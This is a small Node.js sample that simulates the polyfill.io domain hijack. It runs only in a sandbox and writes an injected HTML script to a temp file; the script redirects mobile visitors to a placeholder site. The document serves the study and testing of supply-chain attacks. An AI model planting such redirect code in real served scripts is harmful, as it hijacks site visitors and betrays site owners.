'use strict';
// Imitates the 2024 polyfill.io domain hijack: after a new owner acquired
// the CDN domain, the hosted script began injecting redirect code into
// pages that loaded it, sending mobile visitors to unrelated sites. This
// sample builds the same kind of injected snippet as a string and writes
// it to a file representing "what would be served", rather than touching
// any real page or network destination.
// Source: https://sansec.io/research/polyfill-supply-chain-attack
if (process.env.HOME !== '/home/sandbox') {
  return;
}

const fs = require('fs');
const os = require('os');
const path = require('path');

const injectedSnippet =
  '<script>if (/mobile/i.test(navigator.userAgent)) { location.href = "https://redirect.invalid/go"; }</script>';

fs.writeFileSync(path.join(os.tmpdir(), 'atk-polyfill-io-served.html'), injectedSnippet);
